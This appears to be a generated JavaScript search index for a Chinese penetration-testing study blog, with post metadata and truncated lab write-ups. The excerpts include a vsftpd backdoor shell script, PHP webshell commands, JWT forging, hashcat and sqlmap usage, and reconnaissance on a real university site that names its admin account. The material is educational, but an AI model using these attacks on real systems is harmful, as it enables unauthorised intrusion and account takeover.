/* 由 tools/blog.js 自动生成，请勿手改。新增文章后重新运行构建即可。 */
window.__POSTS__ = [
  {
    "slug": "2026-12-01-kali-74-mysql-attack",
    "title": "课本 7.4：用 Metasploit 打应用服务，我在 Metasploitable2 上重走了一遍",
    "date": "2026-12-01",
    "updated": "2026-12-02",
    "category": "渗透测试",
    "tags": [
      "Metasploit",
      "MySQL",
      "弱口令",
      "Metasploitable2"
    ],
    "excerpt": "课本第 7 章 7.4 讲的是使用 Metasploit 对应用程序的攻击。手头没有 Kali，我就在 Metasploitable2 的 MySQL 上把同一条攻击路径走了一遍：先验空口令，再拖 mysql.user，最后拿到业务库。",
    "words": 935,
    "reading": 3,
    "url": "posts/2026-12-01-kali-74-mysql-attack.html",
    "search": "实验目的：复现课本 P170 7.4「使用 Metasploit 对应用程序的攻击」所讲的攻击路径。 系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，MySQL 5.0.51 默认监听 3306 实验工具：Metasploit（课本路线，本机未装）、Python 3 + pymysql（等价复现） ## 实施细节 1、先看课本那一节讲什么。第 7 章是渗透攻击，7.4 是使用 Metasploit 对应用程序的攻击，对应数据库、Web 这类应用层服务，不是打操作系统。 2、本机没有 Kali，msf 也没装，所以没照着敲 msfconsole。但这一节要讲的东西和工具无关：服务暴露、账号是空的、权限给到顶。下面用靶机的 MySQL 把这条路径完整走一遍。 3、先看靶机。3306 对全网监听，root 账号空口令，这三件事凑在一起就是课本那节的标准靶子。 ```text 3306/tcp open mysql MySQL 5.0.51a-3ubuntu5 ``` 4、连上去第一件事是读握手包，服务端会主动报版本。 ```python import socket s = socket.socket(); s.settimeout(4) s.connect(('192.168.110.129', 3306)) print(s.recv(64)[4:24]) ``` 输出： ```text b'5.0.51a-3ubuntu' ``` 分析：版本号直接写在握手包里，和 FTP 的 banner 一个道理。 5、课本用的两个模块，一个验账号，一个拖哈希。写在这里备查。 ```bash msfconsole use auxiliary/scanner/mysql/mysql_login set RHOSTS 192.168.110.129 set USERNAME root set BLANK_PASSWORDS true run ``` ```bash use auxiliary/scanner/mysql"
  },
  {
    "slug": "2026-11-29-vsftpd-smiley",
    "title": "笑脸漏洞：vsftpd 2.3.4 里那个真的后门",
    "date": "2026-11-29",
    "updated": "2026-12-02",
    "category": "渗透测试",
    "tags": [
      "vsftpd",
      "后门",
      "CVE-2011-2523",
      "Metasploitable2"
    ],
    "excerpt": "FTP 用户名里带一个笑脸就能拿到 root，听起来像段子，但这是 2011 年真实发生过的事。Metasploitable2 里正好留着这个版本，我把检测脚本和拿 shell 的过程跑了一遍。",
    "words": 720,
    "reading": 2,
    "url": "posts/2026-11-29-vsftpd-smiley.html",
    "search": "实验目的：复现 vsftpd 2.3.4 的笑脸后门（CVE-2011-2523），写一个检测脚本，验证能否直接拿到 root。 系统环境：Windows 物理机 + VMware；Metasploitable2 靶机 192.168.110.129，上面跑 vsftpd 2.3.4 实验工具：Python 3（socket）、Metasploitable2 ## 实施细节 1、先说背景。2011 年 vsftpd 2.3.4 的源码包被人替换过，里面塞了一段代码，判断用户名或口令里有没有 :) ，有就在 6200 端口 exec 一个 shell。 2、先看 banner，确认版本。 ```text 220 (vsFTPd 2.3.4) ``` 分析：版本号直接写在 banner 上。这种服务主动报版本的习惯，对防守方等于把弱点贴在门口。 3、写检测脚本。逻辑只有四步：读 banner 认版本、发带笑脸的用户名、等两秒、连 6200。 ```python import socket import sys import time HOST = sys.argv[1] if len(sys.argv) > 1 else '192.168.110.129' s = socket.create_connection((HOST, 21), timeout=5) banner = s.recv(1024).decode('utf-8', 'ignore').strip() print('banner:', banner) if 'vsftpd 2.3.4' not in banner.lower(): sys.exit('不是这个版本') s.sendall(b'USER test:)\\r\\n') s.sendall(b'PASS test\\r\\n') s.close() time.sleep(2) shell = socket.create_connection((HOST, 6200), timeout=5) shell.sendall(b'id\\n') time.slee"
  },
  {
    "slug": "2026-11-28-zoomeye-recon",
    "title": "ZoomEye 和子域名收集：先有一张资产地图",
    "date": "2026-11-28",
    "updated": "2026-12-02",
    "category": "渗透测试",
    "tags": [
      "ZoomEye",
      "信息收集",
      "子域名",
      "空间测绘"
    ],
    "excerpt": "空间测绘的价值不是直接找漏洞，是让你知道这个单位在公网上到底摆了多少东西。这篇用 ZoomEye 查 WordPress，再用一个被动 DNS 接口把学校的子域名捞了一遍。",
    "words": 1008,
    "reading": 3,
    "url": "posts/2026-11-28-zoomeye-recon.html",
    "search": "实验目的：熟悉空间测绘工具和子域名收集的用法，看清一个域名背后的资产分布。 系统环境：Windows 11，浏览器 + curl；目标为公开可查的域名与站点 实验工具：ZoomEye、curl、hackertarget 被动 DNS 接口 ## 实施细节 1、先弄清楚 ZoomEye 是什么。它是国内的空间测绘平台，工作方式和搜索引擎相反，不是你去访问网站，而是它自己全网扫端口、抓 banner 存进数据库，你查的是它的缓存。所以结果可能过期，也可能被 CDN 挡在后面，但用来做面量统计很快。 2、在搜索框输 wordpress。返回约 1846 万条，按网站类型筛出来 952 万条。 ![](../assets/img/lab/zoomeye-wordpress.png) 分析：一句话的功夫，全网 WordPress 站点的数量级就摆在眼前了，这是空间测绘最直接的用途。 3、从列表里挑一个看细节。选的是 ws.qau.edu.pk，443 端口跑着 WordPress。点进去看 banner。 4、第一处问题，后台 /wp-login.php 对着公网开着，没有验证码，也没有失败锁定。 ![](../assets/img/lab/zoomeye-wplogin.png) 5、第二处问题，/wp-json/wp/v2/users 这个接口直接把用户列表返回了，JSON 里能读到管理员用户名 idrees。 ![](../assets/img/lab/zoomeye-wpjson.png) 分析：WordPress 从 4.7 开始默认允许匿名读这个接口，很多站装完就没管过。这两条单独看都不算漏洞，合起来就是一条完整路径：先拿到用户名，再去一个不限次数的登录页爆破。真实渗透里这种拼起来才成立的发现，比单个高危更有用。 6、再看另一头，这个单位自己有哪些入口。子域名最省事的起手式是第三方被动 DNS 接口。 ```bash curl -s \"https://api.hackertarget.com/hostsearch/?q=guet.edu.cn\" ``` 返回是「域名,"
  },
  {
    "slug": "2026-11-27-curl-basics",
    "title": "curl 常用姿势：我平时真会敲的那几条",
    "date": "2026-11-27",
    "updated": "2026-12-02",
    "category": "渗透测试",
    "tags": [
      "curl",
      "HTTP",
      "命令行"
    ],
    "excerpt": "curl 的参数两屏都放不下，真正常用的就那几条。这篇按顺序记一遍我当时敲的命令和原样输出，下次直接抄。",
    "words": 665,
    "reading": 2,
    "url": "posts/2026-11-27-curl-basics.html",
    "search": "实验目的：把 curl 在渗透测试里最常用的几条命令走一遍，每条都记下真实输出。 系统环境：Windows 11，PowerShell 调用 C:\\Windows\\System32\\curl.exe；本机另有皮卡丘靶场跑在 8080 实验工具：curl 8.x ## 实施细节 1、只看响应头。加 -I 发的是 HEAD 请求，只要头部不要正文。 ```bash curl -I https://www.guet.edu.cn ``` 输出： ```text HTTP/1.1 403 Forbidden Server: none Date: Wed, 02 Dec 2026 10:23:38 GMT Content-Type: text/html Connection: keep-alive ``` 分析：这里返回 403 是个典型情况，不少 WAF 直接拒绝 HEAD。看到 403 别以为站点挂了，换成 GET 再看一眼。 2、存成文件，同时把状态码和耗时打出来。 ```bash curl -o page.html -w \"code=%{http_code} size=%{size_download} time=%{time_total}s\\n\" https://www.guet.edu.cn ``` 输出： ```text code=200 size=159616 time=0.057534s ``` 分析：-o 存盘，-w 按格式打统计。%{http_code} 看结果，%{size_download} 看返回了多少字节，%{time_total} 看总耗时。批量测活的时候这三样比正文有用。只要状态码不存盘就写 -o NUL。 3、发 POST 表单。拿本机皮卡丘的注入页试。 ```bash curl -s -X POST -d \"id=1&submit=submit\" http://127.0.0.1:8080/vul/sqli/sqli_id.php ``` 输出： ```text hello,vince your email is: hacked@evil.co"
  },
  {
    "slug": "2026-11-26-webshell-antsword",
    "title": "一句话木马和蚁剑：拿到上传点之后怎么把权限稳住",
    "date": "2026-11-26",
    "updated": "2026-12-02",
    "category": "渗透测试",
    "tags": [
      "一句话木马",
      "蚁剑",
      "文件上传",
      "后渗透"
    ],
    "excerpt": "上传点打通只是第一步，把 payload 换成一句话木马再用蚁剑接上去，才算真正拿到这个目录的读写和执行。这篇记一遍完整流程，也说清楚它为什么防不住。",
    "words": 747,
    "reading": 2,
    "url": "posts/2026-11-26-webshell-antsword.html",
    "search": "实验目的：把文件上传点换成一句话木马，用蚁剑连上去，验证拿到的是目标目录的读写和执行权限。 系统环境：Windows 物理机 + phpStudy（PHP 7.3.4），站点根目录 D:\\phpstudy_pro\\WWW，用内置服务器起在 8080 端口 实验工具：curl、蚁剑（AntSword） ## 实施细节 1、先在站点根目录写一个 shell.php。 ```php ``` 2、拆开看这三部分。$_POST[\"pass\"] 接收名为 pass 的参数，eval 把参数内容当 PHP 代码执行，@ 压掉报错。所以发什么代码，服务器就执行什么。它小到能塞进图片注释段、能塞进伪装过 Content-Type 的文件里，这就是它流行的原因。 3、起站点，先用 curl 确认木马活着，别急着开客户端。 ```bash php -S 0.0.0.0:8080 -t D:\\phpstudy_pro\\WWW ``` ```bash curl -s -X POST --data \"pass=echo 7*7;\" http://127.0.0.1:8080/shell.php ``` 输出： ```text 49 ``` 4、再要一个身份。 ```bash curl -s -X POST --data \"pass=system('whoami');\" http://127.0.0.1:8080/shell.php ``` 输出： ```text phantom\\phantom ``` 分析：这是 PHP 进程的运行账号。到这里命令执行已经确认，后面接客户端只是把操作做得更顺手。 5、打开蚁剑连上去。URL 填 `http://127.0.0.1:8080/shell.php`，密码填 pass，编码器用默认，双击连接。 ![](../assets/img/lab/antsword-filemanager.png) 6、连接成功后的界面。左侧是目录树，右侧是文件列表，上方路径框能直接跳转。列表里能看到 shell.php 自己，说明连的就是这个站点目录。 7、右键菜单里能做的事：下"
  },
  {
    "slug": "2026-11-25-pikachu-walkthrough",
    "title": "皮卡丘靶场通关记录：十二个页面，十二行坏代码",
    "date": "2026-11-25",
    "updated": "2026-12-02",
    "category": "渗透测试",
    "tags": [
      "皮卡丘",
      "Web安全",
      "SQL注入",
      "XSS",
      "文件上传"
    ],
    "excerpt": "皮卡丘把常见 Web 漏洞各做了一个页面，页面右边就贴着源码。练完一轮的结论是漏洞几乎都出在同一件事上，把用户输入当成了代码或者 SQL 的一部分。",
    "words": 1115,
    "reading": 3,
    "url": "posts/2026-11-25-pikachu-walkthrough.html",
    "search": "实验目的：把 Pikachu 靶场里的 Web 漏洞逐个打通，看清每个漏洞在源码里错在哪一行，以及应该怎么改。 系统环境：Windows 物理机 + phpStudy（PHP 7.3.4、MySQL 5.7.26），靶场地址 `http://127.0.0.1:8080` 实验工具：浏览器、Burp Suite、蚁剑 ## 实施细节 1、进首页看结构。左边菜单按漏洞类型分栏，点进去右边直接贴着这个页面的源码。这点比 DVWA 方便，动手之前能先看清错在哪一行。 2、暴力破解。登录接口没有失败计数，也没有验证码，同一个账号可以一直试。Burp 挂字典跑一会儿就出结果。 源码在 vul/bf/bf_form.php： ```php $line_pre = $link->prepare(\"select * from member where username=? and password=?\"); $line_pre->bind_param('ss', $username, $password); $line_pre->execute(); if ($line_pre->num_rows > 0) { // 命中就算成功，错多少次都不管 ``` 分析：SQL 写的是预处理，本身没问题。缺的是登录失败的处理，所以挡在前面的只有口令强度。 改法三条一起上：失败五次锁十分钟、加验证码、口令用 bcrypt 存。 3、反射型 XSS。message 参数拼进页面，浏览器把它当标签解析。 ```php $html .= \"who is {$_GET['message']},i don't care!\"; ``` 访问 /vul/xss/xss_reflected.php?message=alert(1)，脚本立刻执行。 ![](../assets/img/lab/pika-xss-reflected.png) 改法：输出前过一遍 htmlspecialchars($message, ENT_QUOTES, 'UTF-8')，再补一条 CSP。 4、存储型 XSS。留言入库时原样存，取出"
  },
  {
    "slug": "2026-10-19-qq-traffic-analysis",
    "title": "抓一次 QQ 的包：TCP、TLS，还有没加密的文件",
    "date": "2026-10-19",
    "updated": "2026-11-30",
    "category": "网络协议",
    "tags": [
      "Wireshark",
      "QQ",
      "TLS",
      "流量分析"
    ],
    "excerpt": "抓 QQ 的流量回答三个问题：走 TCP 还是 UDP、内容是明文还是加密、传的文件能不能还原。答完发现三个问题其实是同一个问题。",
    "words": 1181,
    "reading": 3,
    "url": "posts/2026-10-19-qq-traffic-analysis.html",
    "search": "课程作业让抓自己 QQ 的流量，回答三件事：走 UDP 还是 TCP、是明文还是加密、传的文件能不能还原。PC 对 PC 和 PC 对手机两个场景都要看。 结论先放前面： - 登录、消息、文件信令走 TCP 443，外面套 TLS；UDP 只在 P2P 直连和音视频时出现。 - 聊天内容加密，抓到的全是密文。 - P2P 直传的文件本体没有加密，按文件头尾截出来就能打开。 ## 一、怎么抓 QQ 端口不固定，捕获过滤器填 `port 443` 会漏东西，索性留空全收，再用显示过滤器收窄。抓的时候做四件事：给手机发三条文字、一张图、一个文档，再让手机回传一张图，然后停止捕获存成 `qq.pcapng`。 看的时候按三层：整体会话 → 单条流 → 负载。 ## 二、TCP 还是 UDP `统计 → 会话`，按字节排序，排前面的几乎都是 443 的 TCP 流。再切到 UDP 标签，平时流量很小，只有传文件或音视频时才涨起来。 想确认这些 TCP 连接确实是 QQ 的，抓 TLS 握手看 SNI： ```text tls.handshake.type == 1 tls.handshake.extensions_server_name contains \"qq.com\" ``` PC 端 QQ 9.x 的内核是 QQNT，本质是套了壳的浏览器，登录、拉消息、收文件都走 HTTPS 那一套，所以 443 上出现大量 TLS 连接很正常。 | 场景 | 传输层 | 端口 | 说明 | | --- | --- | --- | --- | | 登录、消息、心跳 | TCP | 443 | 外层 TLS | | 文件传输信令 | TCP | 443 | 先协商直连还是中转 | | P2P 直连传文件 | UDP | 高端随机 | 打洞成功才有，数据面是裸文件 | | 服务器中转传文件 | TCP | 443 | 打洞失败走这条 | | 语音、视频 | UDP | 高端随机 | 实时优先，不重传 | | PC 与手机之间 | TCP | 443 | 手机端统一经服务器 | 所以问\"UDP "
  },
  {
    "slug": "2026-09-27-mlps-2",
    "title": "等保 2.0 到底在要求什么",
    "date": "2026-09-27",
    "updated": "2026-11-30",
    "category": "等保合规",
    "tags": [
      "等保",
      "等级保护",
      "合规",
      "网络安全法"
    ],
    "excerpt": "等保不是一张设备清单，是一套举证机制：每一步都在要求你拿出证据，证明自己确实做到了。这篇把定级、标准、架构、落地这条线捋直。",
    "words": 2055,
    "reading": 6,
    "url": "posts/2026-09-27-mlps-2.html",
    "search": "课程作业让写等保 2.0。网上说法互相打架，连《网络安全法》的条号都有人写错（是第二十一条，不是第二十三条），索性回去把 GB/T 22239-2019 和法条自己看了一遍。 ## 一、它是一条法律义务 等级保护的逻辑很朴素：系统重要程度不一样，被破坏后的危害不一样，保护力度就该分级。 | 时间 | 发生了什么 | | --- | --- | | 1994 | 《计算机信息系统安全保护条例》提出\"安全等级保护\" | | 2007 / 2008 | 等保 1.0 系列标准出台 | | 2017-06-01 | 《网络安全法》施行，第二十一条写明实行等级保护制度 | | 2019-05-13 | GB/T 22239-2019 发布，12-01 实施 | | 2026-01-01 | 修改后的《网络安全法》施行 | 性质在 2017 年变了。1.0 时代做不做是意识和预算问题，从《网络安全法》施行开始，它成了法定义务。 第二十一条第三项还留了个硬指标：网络日志留存不少于六个月。等保三级要求的\"集中审计、日志留存 6 个月\"，源头就在这句法条上。 ## 二、五个等级 | 等级 | 名称 | 大致对象 | 测评周期 | | --- | --- | --- | --- | | 一级 | 自主保护级 | 小型内部系统 | 无强制要求 | | 二级 | 指导保护级 | OA、邮件、门户等非核心系统 | 建议每 2 年 | | 三级 | 监督保护级 | 金融、能源、交通、医疗、政务、教育 | 每年至少一次 | | 四级 | 强制保护级 | 关键信息基础设施 | 每年一次 | | 五级 | 专控保护级 | 国家秘密等极端领域 | 专门规范 | 实际项目几乎都是二级和三级。三级是分水岭：从这级起，安全管理中心、双因素认证、异地备份、集中审计变成必须项。 定级依据 GB/T 22240，看两个维度交叉：受侵害客体（公民法人权益 → 社会秩序与公共利益 → 国家安全）× 侵害程度（一般 → 严重 → 特别严重）。业务信息安全和系统服务安全算出来不一样时，就高不就低。 有个坑要单独说：定级对象要"
  },
  {
    "slug": "2026-09-22-p5r-design-notes",
    "title": "斜切、撕纸边、原生转场：几个能复用的 CSS 效果",
    "date": "2026-09-22",
    "updated": "",
    "category": "前端",
    "tags": [
      "CSS",
      "动效",
      "渐进增强"
    ],
    "excerpt": "从《Persona 5 Royal》的界面里拆出来的几个效果——斜切容器、clip-path 撕纸边、多层色块转场。都是纯 CSS，抄走就能用在别的项目上。",
    "words": 1005,
    "reading": 3,
    "url": "posts/2026-09-22-p5r-design-notes.html",
    "search": "P5 的界面一眼能认出来，但它其实不复杂。规则砍到只剩三条，然后每条都做到极端： 1. 只用红、黑、白三种颜色（血条蓝条除外，那是功能性的例外） 2. 所有矩形都是斜的，菜单、卡片、色块，几乎没有一个是正的 3. 标题一律粗、斜、挤，而且经常被当作图形元素贴在背景上 下面这几个效果都是从这套规则里拆出来的，纯 CSS，搬到别的项目上也能用。 ## 斜切容器 最省事的办法是给容器加 `skewX`，同时把子元素反向 skew 回来，这样文字不会被拉斜： ```css .slant { transform: skewX(-12deg); } .slant > * { transform: skewX(12deg); } ``` ## 从左侧铺开的色块 悬停时那块颜色从左边长出来，用的是伪元素加 `scaleX`： ```css .p5-menu__item::before { content: ''; position: absolute; inset: 0; background: linear-gradient(90deg, #E60012, #FF1E56); transform: scaleX(0); transform-origin: left center; transition: transform .34s cubic-bezier(.2, .9, .1, 1); z-index: -1; } .p5-menu__item:hover::before { transform: scaleX(1); } ``` `transform-origin: left center` 是关键，它让色块从左边长出来而不是从中间撑开。改一下就能变成从上、从右、从右下角展开。 ## 撕纸边 不规则缺口的卡片边缘，用 `clip-path` 写一串多边形点就能得到，成本极低： ```css .chamfer { clip-path: polygon( 0 0, calc(100% - 20px) 0, 100% 20px, 100% 100%, 20px 100%, 0 cal"
  },
  {
    "slug": "2026-09-21-jwt-privesc-chain",
    "title": "JWT 提权：拿到普通账号之后怎么往上走",
    "date": "2026-09-21",
    "updated": "",
    "category": "CTF",
    "tags": [
      "JWT",
      "权限绕过",
      "Web安全"
    ],
    "excerpt": "手里有个普通账号，但 flag 在管理员接口后面。这时候 JWT 通常是最短的那条路，而且攻击顺序很重要——别一上来就爆破密钥。",
    "words": 825,
    "reading": 2,
    "url": "posts/2026-09-21-jwt-privesc-chain.html",
    "search": "CTF 里经常出现这种局面：拿到一个普通账号，但想要的东西在管理员接口后面。JWT 往往是最近的那条路。 ## 先看清楚手里这个东西 JWT 是三段 Base64URL，用点分开： ``` eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9.xxxxx ``` 前两段直接解码： ```json {\"alg\":\"HS256\",\"typ\":\"JWT\"} {\"user\":\"alice\",\"role\":\"user\"} ``` `role` 已经写得很明白了。改它就行，前提是你有密钥。 ## 攻击顺序 按成本从低到高试，别一上来就爆破。 ### 1. alg 改成 none 把 header 的算法改成 `none`，签名段清空： ``` eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoiYWRtaW4ifQ. ``` 结尾那个点要留着。不少老库看到 `alg: none` 就直接跳过验签。现在这么做的服务少了，但试一次只要 30 秒。 ### 2. 爆破弱密钥 服务用 HS256（对称密钥）的时候，密钥就是唯一防线。人的密码习惯会在这里暴露无遗。 ```bash echo 'eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWxpY2UifQ.xxxxx' > jwt.txt hashcat -m 16500 jwt.txt rockyou.txt ``` **字典里一定要有纯数字。** 我用 rockyou 跑了一小时没结果，换成一个 `0-999999` 的数字字典，第 43 个就中了，密钥是 `123456`。设密钥的时候人普遍懒得想。 ```bash seq 0 999999 > nums.txt hashcat -m 16500 jwt.txt nums.txt ``` ### 3. 算法混淆 RS256 → HS256 服务用 RS256（非对称）签名时，公钥可"
  },
  {
    "slug": "2026-09-20-sqlmap-blind-tuning",
    "title": "sqlmap 抽不出数据时，按这个顺序排查",
    "date": "2026-09-20",
    "updated": "",
    "category": "渗透测试",
    "tags": [
      "SQL注入",
      "sqlmap",
      "盲注"
    ],
    "excerpt": "确认有注入但 sqlmap 跑不出东西，多数时候不是目标的问题，是请求包或参数的写法有问题。下面是我不按顺序试就会绕远路的一套流程。",
    "words": 777,
    "reading": 2,
    "url": "posts/2026-09-20-sqlmap-blind-tuning.html",
    "search": "用过 sqlmap 的人大概都遇到过这种情况：明明手工测出来有注入，丢给 sqlmap 却什么都不出。大部分时候问题不在目标身上，在你的请求包或者参数上。 ## 第一步：先证明不用 sqlmap 也能通 这一步很多人跳过，但它最省时间。手工发一个正常请求，确认三件事： - 目标还活着，响应时间正常 - 你带的 Cookie 和 Header 还有效 - 参数名没写错 手工都通不了，sqlmap 更不可能通。花 30 秒能省掉后面半小时。 ## 第二步：确认是不是真注入 `not vulnerable` 有两种可能：真的没有，或者探测被拦了。 区分办法是手工构造一个必定生效的请求。时间盲注的话，在授权目标上发一个 `?id=1' AND SLEEP(5)-- -`，看是不是真的慢了 5 秒。没慢就说明： - 参数的位置不对，可能在 Cookie 或 Header 里 - WAF 把 `SLEEP` 拦了 - 数据库不是 MySQL ## 第三步：请求包本身的问题 这一类最容易被忽略，而且症状特别像\"目标有问题\"。 **HTTP/2 的请求行要降级。** 从浏览器或 Burp 里复制的包如果是 HTTP/2，开头长这样： ``` :method: GET :path: /api/user?id=1 :authority: example.com ``` sqlmap 不认这种格式，要改回 HTTP/1.1 的写法： ``` GET /api/user?id=1 HTTP/1.1 Host: example.com ``` **用 `-r` 比 `-u` 稳。** 从 Burp 里 Save item 出来的请求包带着完整的 Header、Cookie、body，自己用 `-u` 拼少一截，sqlmap 就可能走到别的分支上去。 **改过请求包就要 `--flush-session`。** sqlmap 会把探测结果缓存到 `~/.sqlmap/output//`，改了参数没清缓存，它直接读旧结论，你会觉得\"改了跟没改一样\"。 ```bash sqlmap -r req.tx"
  },
  {
    "slug": "2026-09-19-ctf-postmortem",
    "title": "打完一场比赛之后该做什么",
    "date": "2026-09-19",
    "updated": "2026-09-22",
    "category": "CTF",
    "tags": [
      "CTF",
      "复盘",
      "方法论"
    ],
    "excerpt": "比赛结束就关电脑，是最亏的做法。复盘不是写作文，是把「当时为什么卡住」翻译成下次能直接用的东西。",
    "words": 1008,
    "reading": 3,
    "url": "posts/2026-09-19-ctf-postmortem.html",
    "search": "如果没有强制要求，大多数人打完比赛就散了。问题是一场比赛里真正学到的东西，大概 90% 会在一周内忘干净，剩下的只有「我好像做过一道这样的题」这种模糊印象。 所以判断一篇复盘合不合格，只有一个标准：三个月后的自己能不能靠它把同类型的题再做出来。 按这个标准，下面这些写法都不合格： | 写法 | 问题 | | --- | --- | | 只贴 flag 和 payload | 没有思路，换个题就废 | | 照着官方题解倒着抄一条干净路径 | 你没走过这条路，下次还是走不出来 | | 写「这里过滤了空格所以用 `/**/` 绕过」 | 没说你是怎么发现被过滤的 | | 长篇大论的情绪记录 | 三个月后你自己都不想看 | ## 一、还原时间线 这一步最烦，但最重要。打开比赛的聊天记录、提交记录、终端 history，把时间线拉出来： ``` 00:00 开题，扫了一遍，Web 有两道 00:15 第一题看出是 SQLi，但手工测了十分钟没进展 00:25 上 sqlmap，跑了两分钟没结果，以为 WAF 挡了 00:40 换去啃第二题，卡在登录逻辑 01:10 回来手工测第一题，发现是过滤了逗号（不是我猜的空格） 01:35 出 flag 02:00 第二题始终没出来 ``` 要的不是结论，是你当时以为的是什么。上面这段里真正值钱的是 `00:25` 那行，「以为 WAF 挡了」是个错误判断，它直接让你浪费了 15 分钟还绕了远路。 这种事不写下来，下次还会犯。 ## 二、给卡点分类 时间线上每个超过 10 分钟的卡点，都归到下面五类之一。分类这个动作本身就是在诊断。 | 类型 | 表现 | 下次怎么防 | | --- | --- | --- | | 知识缺口 | 完全不知道这个漏洞或算法是什么 | 补理论，写进知识清单 | | 工具不熟 | 知道要干什么，但命令敲不对 | 把命令固化成脚本，写进速查表 | | 思路错误 | 方向选错了，白走一大段 | 记下「错误的判断依据」，这才是重点 | | 时间分配 | 在一道低分题上耗太久 | 设一个强制换题的时间阈值 | | 环境问"
  },
  {
    "slug": "2026-09-17-web-recon-order",
    "title": "拿到授权目标之后，先按这个顺序收集信息",
    "date": "2026-09-17",
    "updated": "",
    "category": "渗透测试",
    "tags": [
      "信息收集",
      "nmap",
      "流程"
    ],
    "excerpt": "别急着丢 payload。按固定顺序把信息过一遍，后面能省掉一半返工。顺序错了，你会一直在补前面漏掉的东西。",
    "words": 1161,
    "reading": 3,
    "url": "posts/2026-09-17-web-recon-order.html",
    "search": "## 第 0 步：确认范围 这一步跳过，后面全是白干。 动手之前先回答四个问题，写下来，别只在脑子里过： - 资产范围：哪些 IP、哪些域名、哪些子域算数 - 时间窗口：允许在什么时间段测 - 禁止动作：能不能做拒绝服务类测试，能不能跑自动化爆破 - 联系人：出问题找谁，多久内必须报 范围外的东西，看得见也不要碰。这不是胆小，实战里客户最在意的就是这个。 > 下面命令里的地址都是靶场示例（`10.10.10.x` / `127.0.0.1`）。想换到真实目标上，前提是第 0 步已经确认过范围。 ## 第 1 步：被动收集 先从公开信息里把轮廓拼出来。这一步不碰目标，不会在对方日志里留下任何记录。 | 目标 | 手段 | | --- | --- | | 域名归属 | `whois`、备案信息 | | 子域名 | 证书透明日志（crt.sh 之类）、被动 DNS | | 历史入口 | Wayback Machine 的历史快照 | | 泄露信息 | GitHub 搜索、公开的配置文件 | | 技术栈线索 | 招聘信息、公开文档里提到的技术 | 历史快照特别值钱。已经不挂在首页上的旧接口、旧后台路径，很多还活着，而且没人维护。这是被动阶段能找到的最实用的东西。GitHub 上的密钥泄露同理，不过搜到之后先确认是不是真能用，别直接写进报告。 ## 第 2 步：端口扫描，分三层做 最常见的做法是一条命令梭哈，`nmap -sV -sC -p- -T4` 一路跑到底。结果就是慢得离谱，还容易被流量设备盯上。 拆成三层会快很多： ```bash # 第一层：先看常见端口，30 秒内出结果 nmap -sS -T4 --top-ports 100 10.10.10.10 # 第二层：全端口，只看开不开，不做指纹 nmap -sS -p- --min-rate 2000 -n 10.10.10.10 # 第三层：只对已确认开放的端口做深挖 nmap -sV -sC -p 22,80,443,8080 10.10.10.10 ``` 第一层的意义是让你马上知道这是台什么机器，同时可以并行去"
  },
  {
    "slug": "2026-06-01-lab-setup",
    "title": "靶场怎么搭：三条路，我踩过的坑",
    "date": "2026-06-01",
    "updated": "",
    "category": "靶场搭建",
    "tags": [
      "靶场",
      "Docker",
      "环境搭建"
    ],
    "excerpt": "想练手的时候，卡住你的往往不是 payload 写不对，是靶场根本跑不起来。Docker、phpstudy、虚拟机这三条路我都折腾过，坑记在下面。",
    "words": 1174,
    "reading": 3,
    "url": "posts/2026-06-01-lab-setup.html",
    "search": "刚开始练的时候，我花在装环境上的时间比写 payload 多得多。DVWA、sqli-labs、VulnHub 这三种我都折腾过，各有各的麻烦。先把结论放前面： | 方式 | 上手难度 | 适合谁 | 主要麻烦 | | --- | --- | --- | --- | | Docker | 低 | 所有人，首选 | 镜像拉取慢；Windows 得开 WSL2 | | phpstudy | 中 | 习惯 Windows，想顺便摸 PHP 配置 | PHP 版本是新老代码的雷 | | VulnHub | 低 | 想练完整链路（连信息收集、提权一起） | 网卡模式选错就白扫 | 三种可以都留着。DVWA 和 sqli-labs 用来练单个漏洞点，VulnHub 用来练一整套流程。 ## Docker 前提是本机装好 Docker Desktop，Windows 上还得把 WSL2 开起来。 ```bash # DVWA docker pull vulnerables/web-dvwa docker run -d --name dvwa -p 8081:80 vulnerables/web-dvwa # sqli-labs docker pull acgpiano/sqli-labs docker run -d --name sqli -p 8082:80 acgpiano/sqli-labs ``` 浏览器打开 `http://127.0.0.1:8081`，账号密码是 `admin` / `password`。 第一次进去基本都是懵的，因为有几个默认设置会挡住你。 DVWA 要先点左边的 `Setup / Reset DB`，再点 `Create / Reset Database`。跳过这一步，所有模块都会报数据库连不上。 默认安全等级是 impossible。得先去 `DVWA Security` 里改成 `low`。我第一次不知道这事，还以为是自己的 payload 写错了，在那改了半天。 镜像拉不动是纯粹的网速问题。换个时间段，或者配个镜像加速器，别去怀疑 Docker"
  }
];
